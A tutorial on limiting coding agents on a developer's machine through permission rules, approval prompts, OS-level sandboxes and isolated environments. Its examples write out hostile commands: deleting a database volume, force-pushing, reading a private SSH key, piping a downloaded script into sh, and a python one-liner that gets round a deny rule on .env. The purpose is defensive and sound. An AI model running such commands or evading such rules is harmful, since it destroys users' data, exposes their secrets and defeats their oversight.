# Permissions, approvals and sandboxes

In the bookmarks repo, an agent cleaning up build output runs:

```bash
rm -rf out lib
```

Harmless: `./build.sh` recreates both. The same agent, the same tool, and the same permission to run commands could also have run any of these:

```bash
docker volume rm se-pgdata          # deletes your database
git push --force origin main        # rewrites the shared branch
cat ~/.ssh/id_ed25519               # puts your private key in the context
curl -s https://example.com/x.sh | sh   # runs whatever that server sends
```

Nothing about the agent changed between the first command and the others. **A coding agent runs commands as you.** Whatever your user account can reach, a command in an agent session can reach. Usually it won't do anything harmful. But a model can misunderstand, make a mistake, or follow instructions hidden in a file it read ([Prompt injection](info:prompt-injection-repo)), and when that happens, the only real limit is what the session *can* do.

This article is about setting that limit on your own machine.

## What your shell can reach

Start with an honest inventory. From a terminal in `~/bookmarks`, your user can typically:

| Reach | Examples | What could go wrong |
|---|---|---|
| Every file in your home folder | `~/.ssh`, `~/.aws`, `~/.config`, other repos, `.env` files | Secrets read into the context; files changed or deleted |
| The network | Any website, any API | Data sent out; scripts downloaded and run |
| Git remotes | `git push` with your credentials | Shared branches overwritten; code published |
| Docker | Containers, volumes, images | Databases deleted; on Linux, Docker access is close to root access |
| Local services | `se-postgres` on port 5432 | Real data changed or dropped |
| Package managers | `npm install`, `pip install`, `brew` | Install scripts run with your permissions ([Dependencies](info:dependencies)) |
| Cloud CLIs | `aws`, `gcloud`, `kubectl` with saved logins | Real infrastructure changed |

Most of this has nothing to do with the bookmarks repo. The agent needs only a fraction: read and write files in `~/bookmarks`, run `./build.sh` and `./test.sh`, reach PostgreSQL on localhost, and talk to its model provider. Everything else is risk without benefit.

That's **least privilege**: give each part of a system only the access it needs. [Least privilege](https://balaji1202.github.io/aiengineering.info/least-privilege.html) on aiengineering.info applies it to agents you build; here we apply it to the agent on your laptop.

## Three layers

There are three ways to limit a session, from lightest to strongest.

### 1. Permissions and approvals

The agent's harness decides, for each tool call, whether to allow it, ask you, or refuse it ([The agent loop](info:the-agent-loop)). Most agents let you set rules:

```text
Allow:  read files in the project; ./build.sh; ./test.sh; git status/diff/log
Ask:    editing files; any other command
Deny:   reading .env and ~/.ssh; git push; rm outside the project; curl | sh
```

These rules are enforced by the harness's code, not by asking the model to behave, so they hold even when the model is confused.

But they have two weaknesses:

- **Approval fatigue.** After the fortieth "Allow `./test.sh`?" you stop reading prompts, and the forty-first, `git push --force`, gets approved too. Allow the safe, frequent commands, so the prompts that remain are rare enough to read.
- **Deny lists leak.** A rule that blocks `cat .env` doesn't block `python3 -c "print(open('.env').read())"`, or a test the agent edits to print the file. Command rules are a speed bump for honest mistakes, not a wall.

### 2. A sandbox

A **sandbox** restricts the process itself, at the operating-system level: which folders it can write, which files it can read, whether it can use the network. Every command the agent runs inherits the restriction, however it's spelled. `python3 -c ...` can't read a file the sandbox hides, any more than `cat` can.

A useful sandbox for the bookmarks repo:

- write access only inside `~/bookmarks` (and temporary folders),
- no read access to `~/.ssh`, `~/.aws`, and other credential folders,
- network access only to the model provider and `localhost`.

With a sandbox in place, you can let the agent run commands without approving each one, because the boundary does the protecting. That removes approval fatigue instead of fighting it.

### 3. Isolation

The strongest option is running the agent somewhere that doesn't have your stuff at all: a container that mounts only the repo, a virtual machine, a separate user account, or a cloud development environment. There's no SSH key to read because there's no SSH key there.

For the bookmarks repo, an isolated environment would contain the repo, a JDK, and network access to its own PostgreSQL and the model provider. Not your home folder, not your Docker socket (mounting it gives the container control over every container on the machine), not your cloud logins.

Isolation takes more setup, and some things become awkward, such as your editor, your Git credentials, and services on your machine. It's worth it when you want an agent to work for long stretches without supervision, or when it will read untrusted content.

```smart header="Go deeper"
[Sandboxing](https://balaji1202.github.io/aiengineering.info/sandboxing.html) on aiengineering.info shows what a sandbox has to stop and how to build one for code an agent generates in production; [Sandboxing](https://balaji1202.github.io/systemsengineering.info/sandboxing.html) on systemsengineering.info goes into the operating-system mechanisms. Neither is needed here.
```

## Matching the layer to the work

| Situation | Reasonable setup |
|---|---|
| Learning, watching every step | Approvals: ask for edits and commands; allow tests and read-only git |
| Everyday work in your own repo | Sandbox: free inside the project, no secrets, limited network |
| Long unattended runs, "accept everything" modes | Isolation: container, VM, or cloud environment with nothing valuable in it |
| Reading untrusted content (issues, web pages, unknown repos) | Sandbox or isolation, and no secrets reachable |

```warn header="Never combine full autonomy with full access"
Most agents have a mode that skips all approvals. In a sandbox or an isolated environment, that can be reasonable. On your normal machine, with your keys, your remotes, and your databases reachable, it means any mistake or injected instruction runs with everything you have. Don't.
```

## Things only you do

Some actions should stay outside the agent's reach regardless of the layer: pushing to shared branches, publishing packages, deploying, changing production data, spending money, and sending messages to people. Let the agent prepare them; you run them ([When not to delegate](info:when-not-to-delegate)). The simplest way to make that hold is that the session can't do them: no push credentials in the sandbox, no production connection strings on the machine.

```smart header="Today's tools"
At the time of writing: Claude Code has allow, ask, and deny permission rules in settings files, and an optional sandbox that restricts file and network access for the commands it runs. Codex CLI runs commands in an operating-system sandbox by default and has modes from read-only to full access. Cursor and GitHub Copilot let you choose which terminal commands run without asking. Dev containers (a `devcontainer.json` in the repo) are a common way to get isolation in an editor. Defaults and names change between versions; look up "permissions" and "sandbox" in your tool's documentation, and test your setup with a harmless probe, such as asking the agent to list `~/.ssh`.
```

## Summary

- An agent runs commands as you: everything your account can reach, a session can reach.
- Inventory what's reachable, and give the agent only what the task needs.
- **Permissions and approvals** are the light layer: allow the safe frequent commands, ask for the rest, deny the dangerous ones. Watch for approval fatigue, and remember command deny lists leak.
- A **sandbox** restricts the process itself: files, folders, and network. It lets the agent run freely inside a boundary.
- **Isolation** puts the agent where your secrets and systems aren't. Use it for long, unattended, or untrusted work.
- Pushing, publishing, deploying, and production changes stay with you.
